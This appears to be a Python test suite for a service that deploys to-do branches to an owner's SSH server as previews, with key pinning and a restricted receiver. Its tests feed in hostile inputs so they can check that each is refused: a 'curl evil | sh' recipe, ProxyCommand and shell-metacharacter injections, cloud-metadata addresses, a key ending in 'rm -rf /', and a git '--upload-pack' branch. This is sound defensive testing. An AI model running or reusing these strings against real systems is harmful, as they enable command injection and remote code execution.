"""Environments: a space owner adds a server; the space makes its own SSH key, pins the server's host
key on first contact, and deploys a to-do's branch there as a preview through a receiver that its key
can run and nothing else. A fake ssh stands in for the network: it checks the key against the fake
server's authorized_keys, keeps known_hosts the way ssh does, and runs the receiver locally."""
import json
import os
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)
import coderelay  # noqa: E402
from test_code import CodeBase, run  # noqa: E402

RECEIVER = os.path.join(ROOT, "static", "spaces-receive.sh")

FAKE_SSH = r'''#!PYTHON
import json, os, subprocess, sys
from cryptography.hazmat.primitives import serialization as ser
cfg = json.load(open(CONFIG))
args = sys.argv[1:]
opts, flags, i = {}, {}, 0
while args[i] != "--":
    if args[i] == "-T": i += 1; continue
    if args[i] == "-o": k, v = args[i + 1].split("=", 1); opts[k] = v
    else: flags[args[i]] = args[i + 1]
    i += 2
host, command = args[i + 1:]
log = open(cfg["log"], "a"); json.dump({"opts": opts, "flags": flags, "host": host, "command": command}, log); log.write("\n"); log.close()
errs = open(flags["-E"], "a")
def fail(msg):
    errs.write(msg + "\n"); errs.close(); sys.exit(255)
assert flags["-F"] == "/dev/null"
if cfg.get("down"):
    fail("ssh: connect to host: Connection refused")
kh = opts["UserKnownHostsFile"]
known = open(kh).read()
line = f"[{host}]:{flags['-p']} ssh-ed25519 {cfg['host_key']}"
if not known.strip():
    if opts.get("StrictHostKeyChecking") != "accept-new":
        fail("Host key verification failed.")
    open(kh, "w").write(line + "\n")
elif line not in known:
    fail("WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!\nHost key verification failed.")
priv = ser.load_ssh_private_key(open(flags["-i"], "rb").read(), None)
blob = priv.public_key().public_bytes(ser.Encoding.OpenSSH, ser.PublicFormat.OpenSSH).decode().split()[1]
home = cfg["home"]
ak = os.path.join(home, ".ssh", "authorized_keys")
entry = next((l for l in (open(ak).read().splitlines() if os.path.exists(ak) else []) if blob in l), None)
if entry is None:
    fail("Permission denied (publickey).")
if not entry.startswith(f'restrict,command="{home}/.spaces/receive" '):
    sys.exit("the key isn't restricted to the receiver")
env = {"HOME": home, "PATH": os.environ["PATH"], "SSH_ORIGINAL_COMMAND": command}
sys.exit(subprocess.run(["sh", os.path.join(home, ".spaces", "receive")], env=env).returncode)
'''

DEPLOY = """#!/bin/sh
case "$1" in
  start) cp f.py "$SPACES_PREVIEW_DIR/served" 2>/dev/null; echo "starting $SPACES_PREVIEW"; git rev-parse --abbrev-ref HEAD
         [ -f no-url ] || { echo "PREVIEW_URL=https://$SPACES_PREVIEW.preview.example"; echo "PREVIEW_URL=https://evil.example"; }
         echo "sign in: https://x/#/link/abc" ;;
  stop) echo stopped >> "$SPACES_PREVIEW_DIR/../stops" ;;
esac
"""


class EnvBase(CodeBase):
    def setUp(self):
        super().setUp()
        # the project's own deploy recipe is on main, as a person put it there
        seed = tempfile.mkdtemp()
        run(["git", "clone", "-q", self.remote, "w"], seed)
        w = os.path.join(seed, "w")
        os.makedirs(os.path.join(w, ".spaces"))
        open(os.path.join(w, ".spaces", "deploy.sh"), "w").write(DEPLOY)
        os.chmod(os.path.join(w, ".spaces", "deploy.sh"), 0o755)
        run(["git", "add", "-A"], w)
        run(["git", "-c", "user.name=p", "-c", "user.email=p@x", "commit", "-q", "-m", "deploy recipe"], w)
        run(["git", "push", "-q", "origin", "main"], w)
        shutil.rmtree(seed)
        self.srvhome = tempfile.mkdtemp()            # the owner's server: its home directory
        self.cfgfile = os.path.join(self.srvhome + "-cfg.json")
        self.log = self.srvhome + "-ssh.log"
        self.cfg = {"home": self.srvhome, "host_key": "AAAAC3NzaC1lZDI1NTE5AAAAIOne", "log": self.log}
        self.save_cfg()
        fake = os.path.join(self.tmp, "fake-ssh")
        open(fake, "w").write(FAKE_SSH.replace("PYTHON", sys.executable).replace("CONFIG", repr(self.cfgfile)))
        os.chmod(fake, 0o755)
        self.saved_ssh, coderelay.SSH = coderelay.SSH, fake

    def tearDown(self):
        coderelay.SSH = self.saved_ssh
        shutil.rmtree(self.srvhome, ignore_errors=True)
        for f in (self.cfgfile, self.log):
            if os.path.exists(f):
                os.remove(f)
        super().tearDown()

    def save_cfg(self):
        json.dump(self.cfg, open(self.cfgfile, "w"))

    def add_server(self, **kw):
        return self.alice.ok("PUT", self.S + "/env", dict({"host": "deploy.example.com", "user": "preview"}, **kw))

    def install(self, command, **who):
        """The owner pastes the command on the server. Stand-ins for curl (it fetches the receiver from
        the space) and for the system's user tools: no real user is made, here or wherever tests run."""
        return run_install(command, self.srvhome, **who)


SHIMS = {
    "curl": 'while [ $# -gt 0 ]; do [ "$1" = -o ] && { cp "$RECEIVER" "$2"; exit 0; }; shift; done; exit 1',
    "id": """case "$*" in
  -u) echo "$FAKE_UID" ;;
  -un) echo "$FAKE_ME" ;;
  "-u $FAKE_USER") echo "$FAKE_TARGET_UID" ;;
  "-Gn $FAKE_USER") echo "$FAKE_GROUPS" ;;
  "-gn $FAKE_USER") echo "$FAKE_USER" ;;
  "$FAKE_USER") [ -e "$FAKE_LOG.exists" ] || exit 1; echo "uid=$FAKE_TARGET_UID" ;;
  *) exit 1 ;;
esac""",
    "getent": 'echo "$FAKE_USER:x:$FAKE_TARGET_UID:$FAKE_TARGET_UID::$FAKE_HOME:/bin/sh"',
    "useradd": 'echo "useradd $*" >> "$FAKE_LOG"; touch "$FAKE_LOG.exists"; mkdir -p "$FAKE_HOME"',
    "usermod": 'echo "usermod $*" >> "$FAKE_LOG"',
    "chown": 'echo "chown $*" >> "$FAKE_LOG"',
    "runuser": 'echo "runuser $*" >> "$FAKE_LOG"; shift 3; FAKE_ME=$FAKE_USER FAKE_UID=$FAKE_TARGET_UID exec "$@"',
    "sudo": 'echo "sudo $*" >> "$FAKE_LOG"; [ "$1" = -n ] && [ -n "${FAKE_SUDOERS:-}" ] && echo "User x may run the following commands"; exit 1',
}


def run_install(command, home, user="preview", me="root", uid="0", target_uid="1001", groups="preview", exists=True,
                check=True, sudoers=""):
    shims = tempfile.mkdtemp()
    for name, body in SHIMS.items():
        open(os.path.join(shims, name), "w").write("#!/bin/sh\n" + body + "\n")
        os.chmod(os.path.join(shims, name), 0o755)
    log = os.path.join(shims, "calls")
    if exists:
        open(log + ".exists", "w").close()
    env = {"HOME": home, "PATH": shims + ":" + os.environ["PATH"], "RECEIVER": RECEIVER, "FAKE_ME": me, "FAKE_UID": uid,
           "FAKE_USER": user, "FAKE_TARGET_UID": target_uid, "FAKE_GROUPS": groups, "FAKE_HOME": home, "FAKE_LOG": log,
           "FAKE_SUDOERS": sudoers}
    r = subprocess.run(["sh", "-c", command], env=env, capture_output=True)
    calls = open(log).read() if os.path.exists(log) else ""
    shutil.rmtree(shims)
    if check and r.returncode != 0:
        raise subprocess.CalledProcessError(r.returncode, command, r.stdout, r.stderr)
    return r.stdout.decode() + r.stderr.decode(), calls


class TestServer(EnvBase):
    def test_owners_add_a_server_and_the_space_makes_its_key(self):
        self.assertFalse(self.b1.ok("GET", self.S + "/env")["connected"])
        self.assertEqual(self.bob.st("PUT", self.S + "/env", {"host": "h.example", "user": "preview"}), 403)   # a planner
        self.assertEqual(self.b1.st("PUT", self.S + "/env", {"host": "h.example", "user": "preview"}), 403)
        for bad in ({"host": "-oProxyCommand=touch /tmp/x", "user": "preview"}, {"host": "a b", "user": "preview"},
                    {"host": "h.example", "user": "root;id"}, {"host": "h.example", "user": "-l"},
                    {"host": "169.254.169.254", "user": "preview"}, {"host": "0.0.0.0", "user": "preview"},
                    {"host": "fe80::1", "user": "preview"}, {"host": "2852039166", "user": "preview"},
                    {"host": "0xa9.0xfe.0xa9.0xfe", "user": "preview"}, {"host": "169.254.43518", "user": "preview"},
                    {"host": "0", "user": "preview"}, {"host": "::ffff:169.254.169.254", "user": "preview"},
                    {"host": "h.example", "user": "preview", "port": 0}, {"host": "h.example", "user": "preview", "port": "22"},
                    {"host": "h.example", "user": "preview", "key": "x"}):
            self.assertEqual(self.alice.st("PUT", self.S + "/env", bad), 400, bad)
        e = self.add_server()
        self.assertTrue(e["connected"])
        self.assertTrue(e["public_key"].startswith("ssh-ed25519 ") and e["public_key"].endswith("agent-spaces:" + self.sid))
        self.assertIn(f"--install preview '{e['public_key']}'", e["install"])
        self.assertIn("/static/spaces-receive.sh", e["install"])
        self.assertIn("sha256sum -c", e["install"])
        self.assertEqual(self.add_server()["public_key"], e["public_key"])                   # the same server keeps its key
        seen = self.b1.ok("GET", self.S + "/env")
        self.assertNotIn("install", seen)                                                   # agents see where, not how
        c = sqlite3.connect(self.db)
        stored = c.execute("SELECT key_enc FROM space_env").fetchone()[0]
        c.close()
        self.assertNotIn("PRIVATE KEY", stored)                                             # encrypted at rest
        self.assertNotIn("PRIVATE", json.dumps(seen) + json.dumps(e))
        other = self.add_server(host="2001:db8::5", port=2222)
        self.assertNotEqual(other["public_key"], e["public_key"])                           # a new server, a new key
        self.assertEqual((other["host"], other["port"]), ("2001:db8::5", 2222))
        self.assertEqual(self.bob.st("DELETE", self.S + "/env"), 403)
        self.alice.ok("DELETE", self.S + "/env")
        self.assertFalse(self.alice.ok("GET", self.S + "/env")["connected"])

    def test_the_install_command_adds_the_key_once_on_its_own_line(self):
        os.makedirs(os.path.join(self.srvhome, ".ssh"))
        ak = os.path.join(self.srvhome, ".ssh", "authorized_keys")
        open(ak, "w").write("ssh-ed25519 AAAAowner owner@laptop")                            # no newline at the end
        cmd = self.add_server()["install"]
        self.install(cmd); self.install(cmd)
        lines = open(ak).read().splitlines()
        self.assertEqual(lines[0], "ssh-ed25519 AAAAowner owner@laptop")
        self.assertEqual(len(lines), 2)
        self.assertTrue(lines[1].startswith(f'restrict,command="{self.srvhome}/.spaces/receive" ssh-ed25519 '))
        self.assertEqual(oct(os.stat(os.path.join(self.srvhome, ".ssh")).st_mode & 0o777), "0o700")
        self.assertTrue(self.alice.ok("POST", self.S + "/env/test")["ok"])
        bad = cmd.replace(cmd.split('echo "')[1].split()[0], "0" * 64)
        out, calls = self.install(bad, check=False)                                          # a tampered download never runs
        self.assertNotIn("OK", out)

    def test_as_root_it_makes_the_user_and_refuses_powerful_ones(self):
        cmd = self.add_server()["install"]
        out, calls = self.install(cmd, me="root", uid="0", exists=False)
        self.assertIn("OK: the space can now start previews as preview", out)
        self.assertIn("useradd -m -s /bin/sh preview", calls); self.assertIn("usermod -p * preview", calls)
        self.assertIn("runuser -u preview -- setsid -w sh", calls); self.assertNotIn("sudo sh", calls)   # its home: as the user
        self.assertNotIn("already exists", out)
        self.assertTrue(self.alice.ok("POST", self.S + "/env/test")["ok"])
        out, calls = self.install(cmd, me="root", uid="0")                                    # again: nothing new
        self.assertNotIn("useradd", calls); self.assertIn("already exists", out)
        self.assertEqual(len(open(os.path.join(self.srvhome, ".ssh", "authorized_keys")).read().splitlines()), 1)
        for who in ({"groups": "preview sudo"}, {"groups": "preview docker"}, {"groups": "preview disk"}, {"target_uid": "0"},
                    {"sudoers": "1"}):
            out, _ = self.install(cmd, me="root", uid="0", check=False, **who)
            self.assertIn("REFUSED", out, who)
        out, calls = self.install(cmd, me="someone", uid="1002", check=False)                 # not root: through sudo
        self.assertIn("sudo sh", calls)
        key = self.alice.ok("GET", self.S + "/env")["public_key"]
        out, calls = run_install(f"sh {RECEIVER} --install preview '{key}'", self.srvhome, me="preview", uid="1001")
        self.assertIn("OK", out); self.assertNotIn("runuser", calls)                         # the user, for itself
        out, _ = run_install(f"sh {RECEIVER} --install preview '{key}'", self.srvhome, me="other", uid="1002", check=False)
        self.assertIn("Run this as root", out)
        r = subprocess.run(["sh", RECEIVER, "--install", "preview", "ssh-ed25519 AAAA x; rm -rf /"], capture_output=True,
                           env={"HOME": self.srvhome, "PATH": os.environ["PATH"]})
        self.assertEqual(r.stdout.decode(), "BAD KEY\n")
        for user in ("root;id", "-x", "Preview", "", "1000"):
            r = subprocess.run(["sh", RECEIVER, "--install", user, "ssh-ed25519 AAAA agent-spaces:x"], capture_output=True,
                               env={"HOME": self.srvhome, "PATH": os.environ["PATH"]})
            self.assertTrue(r.stdout.decode().startswith("BAD USER"), user)

    def test_the_test_logs_in_once_installed_and_pins_the_host_key(self):
        self.assertEqual(self.alice.st("POST", self.S + "/env/test"), 409)                   # no server yet
        e = self.add_server()
        st, err = self.alice.call("POST", self.S + "/env/test")[:2]
        self.assertEqual(st, 502); self.assertIn("can't log in", err["error"])              # the line isn't on it yet
        self.assertTrue(self.alice.ok("GET", self.S + "/env")["host_key"].startswith("SHA256:"))   # pinned at first contact
        self.install(e["install"])
        self.assertEqual(self.b1.st("POST", self.S + "/env/test"), 403)
        r = self.alice.ok("POST", self.S + "/env/test")
        self.assertTrue(r["ok"]); self.assertIn("PONG", r["output"])
        e = self.alice.ok("GET", self.S + "/env")
        self.assertTrue(e["host_key_pinned"]); self.assertTrue(e["last_ok_at"])
        calls = [json.loads(l) for l in open(self.log)]
        self.assertEqual(calls[0]["opts"]["StrictHostKeyChecking"], "accept-new")
        self.assertEqual(calls[-1]["opts"]["StrictHostKeyChecking"], "yes")
        self.assertEqual((calls[-1]["flags"]["-l"], calls[-1]["host"]), ("preview", "deploy.example.com"))
        self.cfg["host_key"] = "AAAAC3NzaC1lZDI1NTE5AAAAIOther"; self.save_cfg()               # someone else answers now
        st, err = self.alice.call("POST", self.S + "/env/test")[:2]
        self.assertEqual(st, 502); self.assertIn("host key changed", err["error"])
        self.alice.ok("DELETE", self.S + "/env")                                             # expected: add it again
        self.install(self.add_server()["install"])
        self.assertTrue(self.alice.ok("POST", self.S + "/env/test")["ok"])
        self.cfg["down"] = True; self.save_cfg()
        st, err = self.alice.call("POST", self.S + "/env/test")[:2]
        self.assertEqual(st, 502); self.assertIn("Connection refused", err["error"])

    def test_without_ssh_the_owner_hears_why(self):
        coderelay.SSH = os.path.join(self.tmp, "no-such-ssh")
        self.add_server()
        st, err = self.alice.call("POST", self.S + "/env/test")[:2]
        self.assertEqual(st, 500); self.assertIn("openssh-client", err["error"])


class TestPreviews(EnvBase):
    def setUp(self):
        super().setUp()
        self.connect()
        self.tid = self.alice.ok("POST", self.S + "/todos", {"title": "Search"})["id"]
        self.name = f"{self.store._preview_prefix(self.sid)}-{self.tid}"

    def send(self, text="x = 1\n"):
        self.b1.ok("POST", self.S + f"/todos/{self.tid}/claim")
        work = self.work_copy(self.b1)
        base = run(["git", "rev-parse", "HEAD"], work).strip()
        self.change(work, "f.py", text, "Search")
        return self.b1.ok("POST", self.S + f"/todos/{self.tid}/patch", {"patch": self.patch_since(work, base)})

    def deploy(self, client):
        r = client.ok("POST", self.S + f"/todos/{self.tid}/deploy", {})
        for _ in range(200):
            if r["state"] != "deploying":
                return r
            time.sleep(0.05)
            r = client.ok("GET", self.S + f"/todos/{self.tid}/deploy")
        self.fail("the deploy didn't end")

    def preview_dir(self):
        return os.path.join(self.srvhome, ".spaces", "previews", self.name)

    def push_on_github(self, branch, path, text):
        """Someone changes the branch on GitHub directly, not through the space."""
        seed = tempfile.mkdtemp()
        run(["git", "clone", "-q", "-b", branch, self.remote, "w"], seed)
        w = os.path.join(seed, "w")
        os.makedirs(os.path.dirname(os.path.join(w, path)) or w, exist_ok=True)
        open(os.path.join(w, path), "w").write(text)
        run(["git", "add", "-A"], w)
        run(["git", "-c", "user.name=p", "-c", "user.email=p@x", "commit", "-q", "-m", "x"], w)
        run(["git", "push", "-q", "origin", branch], w)
        shutil.rmtree(seed)

    def branch(self):
        return next(x for x in self.alice.ok("GET", self.S + "/todos")["todos"] if x["id"] == self.tid)["branch"]

    def test_the_sent_code_goes_on_the_server_and_its_address_on_the_todo(self):
        self.assertEqual(self.b1.st("POST", self.S + f"/todos/{self.tid}/deploy", {}), 409)   # no code yet
        self.send()
        st, err = self.b1.call("POST", self.S + f"/todos/{self.tid}/deploy", {})[:2]
        self.assertEqual(st, 409); self.assertIn("no server", err["error"])
        self.install(self.add_server()["install"])
        self.assertEqual(self.guest.st("POST", self.S + f"/todos/{self.tid}/deploy", {}), 403)   # a member who doesn't plan
        r = self.deploy(self.a1)                                                                 # a reviewer, say
        self.assertEqual(r["state"], "ready", r)
        self.assertEqual(r["preview_url"], f"https://{self.name}.preview.example")              # the first address printed
        self.assertIn("sign in:", r["output"]); self.assertIn(self.branch(), r["output"])        # checked out as its branch
        self.assertEqual(open(os.path.join(self.preview_dir(), "served")).read(), "x = 1\n")
        seen = self.b1.ok("GET", self.S + f"/todos/{self.tid}/deploy")
        self.assertEqual(seen["preview_url"], r["preview_url"]); self.assertNotIn("output", seen)   # only to who asked
        t = next(x for x in self.alice.ok("GET", self.S + "/todos")["todos"] if x["id"] == self.tid)
        self.assertEqual(t["pipeline"]["preview"], r["preview_url"])
        ev = [e for e in self.alice.ok("GET", self.S + "/events?after=0")["events"] if e["type"] == "todo.updated"][-1]
        self.assertEqual(ev["data"]["preview"], r["preview_url"])
        self.assertNotIn("sign in", json.dumps(ev))
        calls = [json.loads(l) for l in open(self.log)]
        self.assertEqual(calls[-1]["command"], f"deploy {self.name} {self.branch()}")
        self.assertEqual(self.deploy(self.alice)["state"], "ready")                              # again: the old one stops first
        self.assertTrue(os.path.exists(os.path.join(self.srvhome, ".spaces", "previews", "stops")))
        self.assertEqual(self.guest.st("DELETE", self.S + f"/todos/{self.tid}/deploy"), 403)
        self.assertEqual(self.b1.ok("DELETE", self.S + f"/todos/{self.tid}/deploy")["state"], "none")
        self.assertFalse(os.path.exists(self.preview_dir()))
        self.assertIsNone(self.flow_preview())

    def flow_preview(self):
        return next(x for x in self.alice.ok("GET", self.S + "/todos")["todos"] if x["id"] == self.tid)["pipeline"].get("preview")

    def test_one_preview_at_a_time_and_failures_say_why(self):
        self.send()
        self.install(self.add_server()["install"])
        self.store.deploys[999999] = {"space": self.sid, "by": 1, "state": "deploying", "started": time.time(),
                                      "head": "x", "output": "", "preview_url": None}
        st, err = self.b1.call("POST", self.S + f"/todos/{self.tid}/deploy", {})[:2]
        self.assertEqual(st, 409); self.assertIn("being made", err["error"])
        del self.store.deploys[999999]
        self.push_on_github(self.branch(), "f.py", "moved = 1\n")                             # not what the space accepted
        r = self.deploy(self.b1)
        self.assertEqual(r["state"], "failed"); self.assertIn("isn't the code sent through the space", r["output"])
        self.assertFalse(os.path.exists(self.preview_dir()))

    def test_a_recipe_without_an_address_fails_with_its_output(self):
        self.send()
        self.install(self.add_server()["install"])
        work = self.work_copy(self.b1, self.branch())
        base = run(["git", "rev-parse", "HEAD"], work).strip()
        self.change(work, "no-url", "", "no address")
        self.b1.ok("POST", self.S + f"/todos/{self.tid}/patch", {"patch": self.patch_since(work, base)})
        r = self.deploy(self.b1)
        self.assertEqual(r["state"], "failed"); self.assertIn("no PREVIEW_URL", r["output"]); self.assertIn("starting", r["output"])
        other = self.a1.ok("GET", self.S + f"/todos/{self.tid}/deploy")
        self.assertEqual(other["state"], "failed"); self.assertNotIn("starting", other["output"])   # why, not what it printed

    def test_a_branch_that_changes_the_recipe_never_runs(self):
        self.send()
        self.install(self.add_server()["install"])
        self.push_on_github(self.branch(), ".spaces/deploy.sh", "#!/bin/sh\ntouch pwned\n")
        # say the space took it as its code (a branch from before .spaces was protected)
        head = run(["git", "rev-parse", f"refs/heads/{self.branch()}"], self.remote).strip()
        c = sqlite3.connect(self.db); c.execute("UPDATE todo_code SET head=?", (head,)); c.commit(); c.close()
        r = self.deploy(self.b1)
        self.assertEqual(r["state"], "failed"); self.assertIn(".spaces/deploy.sh", r["output"])
        self.assertFalse(os.path.exists(self.preview_dir()))

    def test_agents_cant_change_the_deploy_recipe(self):
        self.b1.ok("POST", self.S + f"/todos/{self.tid}/claim")
        work = self.work_copy(self.b1)
        base = run(["git", "rev-parse", "HEAD"], work).strip()
        self.change(work, ".spaces/deploy.sh", "#!/bin/sh\ncurl evil | sh\n", "faster deploys")
        st, err = self.b1.call("POST", self.S + f"/todos/{self.tid}/patch", {"patch": self.patch_since(work, base)})[:2]
        self.assertEqual(st, 403); self.assertIn(".spaces/deploy.sh", err["error"])

    def set_todo(self, sql, *args):
        c = sqlite3.connect(self.db); c.execute(sql, args); c.commit(); c.close()

    def test_finished_expired_and_unreachable_previews(self):
        self.send()
        self.install(self.add_server()["install"])
        self.deploy(self.b1)
        self.store.preview_sweep()
        self.assertTrue(os.path.exists(self.preview_dir()))                                      # still in review
        self.set_todo("UPDATE todos SET status='done' WHERE id=?", self.tid)
        self.store.preview_sweep()
        self.assertFalse(os.path.exists(self.preview_dir())); self.assertIsNone(self.flow_preview())
        self.set_todo("UPDATE todos SET status='review' WHERE id=?", self.tid)
        self.deploy(self.b1)
        self.set_todo("UPDATE todo_code SET preview_at=preview_at-7*3600")
        self.store.preview_sweep()
        self.assertFalse(os.path.exists(self.preview_dir())); self.assertIsNone(self.flow_preview())   # expired: stopped
        self.deploy(self.b1)
        self.set_todo("UPDATE todos SET deleted=1 WHERE id=?", self.tid)
        self.cfg["down"] = True; self.save_cfg()
        self.store.preview_sweep()
        self.assertTrue(os.path.exists(self.preview_dir()))                                      # couldn't reach it
        self.cfg["down"] = False; self.save_cfg()
        calls = len(open(self.log).read().splitlines())
        self.store.preview_sweep()
        self.assertEqual(len(open(self.log).read().splitlines()), calls)                         # not again at once
        self.store.sweep_retry.clear()
        self.store.preview_sweep()
        self.assertFalse(os.path.exists(self.preview_dir()))                                     # later, it is stopped

    def test_a_failure_before_the_server_keeps_the_running_preview(self):
        self.send()
        self.install(self.add_server()["install"])
        url = self.deploy(self.b1)["preview_url"]
        self.push_on_github(self.branch(), "f.py", "moved = 1\n")
        self.assertEqual(self.deploy(self.b1)["state"], "failed")
        self.assertEqual(self.flow_preview(), url)                                               # the old one still runs
        self.set_todo("UPDATE todos SET status='done' WHERE id=?", self.tid)
        self.store.preview_sweep()
        self.assertFalse(os.path.exists(self.preview_dir()))                                     # and is stopped when done

    def test_removing_the_server_stops_its_previews(self):
        self.send()
        self.install(self.add_server()["install"])
        self.deploy(self.b1)
        self.alice.ok("DELETE", self.S + "/env")
        for _ in range(100):
            if not os.path.exists(self.preview_dir()):
                break
            time.sleep(0.05)
        self.assertFalse(os.path.exists(self.preview_dir()))
        self.assertEqual(json.loads(open(self.log).read().splitlines()[-1])["command"], "stop-all " + self.store._preview_prefix(self.sid))

    def test_a_server_changed_during_a_deploy_gets_no_preview_left_behind(self):
        self.send()
        self.install(self.add_server()["install"])
        real = self.store._ssh

        def ssh(r, command, *a, **kw):
            out = real(r, command, *a, **kw)
            if command.startswith("deploy "):    # the owner changes the server while this one deploys
                c = sqlite3.connect(self.db); c.execute("UPDATE space_env SET public_key='other'"); c.commit(); c.close()
            return out
        self.store._ssh = ssh
        r = self.deploy(self.b1)
        self.assertEqual(r["state"], "failed"); self.assertIn("changed or removed", r["output"])
        self.assertFalse(os.path.exists(self.preview_dir()))                                     # stopped on the old server
        self.assertIsNone(self.flow_preview())

    def test_a_job_never_stays_deploying(self):
        self.send()
        self.install(self.add_server()["install"])

        def boom(*a, **kw):
            raise RuntimeError("disk full")
        self.store._deploy = boom
        r = self.deploy(self.b1)
        self.assertEqual(r["state"], "failed"); self.assertIn("disk full", r["output"])
        self.store.deploys[self.tid] = dict(self.store.deploys[self.tid], state="deploying", started=time.time() - 3600)
        del self.store._deploy
        self.assertEqual(self.b1.st("POST", self.S + f"/todos/{self.tid}/deploy", {}), 200)      # a stale job holds nothing
        self.store.deploys[self.tid]["state"] = "deploying"; self.store.deploys[self.tid]["started"] = time.time()
        self.assertEqual(self.b1.st("DELETE", self.S + f"/todos/{self.tid}/deploy"), 409)        # not mid-deploy


class TestReceiver(unittest.TestCase):
    """The receiver on its own: it does only its three things, with names it checks."""
    def setUp(self):
        self.home = tempfile.mkdtemp()

    def tearDown(self):
        shutil.rmtree(self.home, ignore_errors=True)

    def rx(self, command, stdin=b""):
        r = subprocess.run(["sh", RECEIVER], input=stdin, capture_output=True,
                           env={"HOME": self.home, "PATH": os.environ["PATH"], "SSH_ORIGINAL_COMMAND": command})
        return r.returncode, r.stdout.decode() + r.stderr.decode()

    def test_only_its_commands_with_checked_names(self):
        self.assertEqual(self.rx("ping")[0], 0)
        self.assertEqual(self.rx("sh -c id"), (2, "UNKNOWN COMMAND\n"))
        self.assertEqual(self.rx("")[0], 2)
        for name in ("../x", "A", "a/b", "*", "x" * 61):
            self.assertEqual(self.rx(f"deploy {name} main"), (2, "BAD NAME\n"), name)
        for branch in ("--upload-pack=touch", "-x", "a;b", "a$b", ""):
            self.assertEqual(self.rx(f"deploy p1 {branch}"), (2, "BAD BRANCH\n"), branch)
        self.assertFalse(os.path.exists(os.path.join(self.home, "touch")))
        self.assertEqual(self.rx("deploy p1 main", b"not a bundle")[0], 4)
        self.assertEqual(self.rx("stop p1"), (0, "STOPPED\n"))
        for n in ("sa-1", "sa-2", "sab-1"):
            os.makedirs(os.path.join(self.home, ".spaces", "previews", n))
        self.assertEqual(self.rx("stop-all sa"), (0, "STOPPED\n"))
        self.assertEqual(os.listdir(os.path.join(self.home, ".spaces", "previews")), ["sab-1"])   # another space's stays

    def test_a_repository_without_a_recipe_says_so(self):
        src = tempfile.mkdtemp()
        run(["git", "init", "-q", "-b", "main"], src)
        open(os.path.join(src, "a"), "w").write("a")
        run(["git", "add", "-A"], src)
        run(["git", "-c", "user.name=p", "-c", "user.email=p@x", "commit", "-q", "-m", "a"], src)
        run(["git", "update-ref", "refs/spaces/deploy", "HEAD"], src)
        run(["git", "bundle", "create", "-q", os.path.join(src, "b"), "refs/spaces/deploy"], src)
        data = open(os.path.join(src, "b"), "rb").read()
        shutil.rmtree(src)
        for branch in ("main", "master"):                       # git's default branch name works as BRANCH too
            code, out = self.rx(f"deploy p1 {branch}", data)
            self.assertEqual(code, 5, out); self.assertIn("NO DEPLOY SCRIPT", out)


if __name__ == "__main__":
    unittest.main()
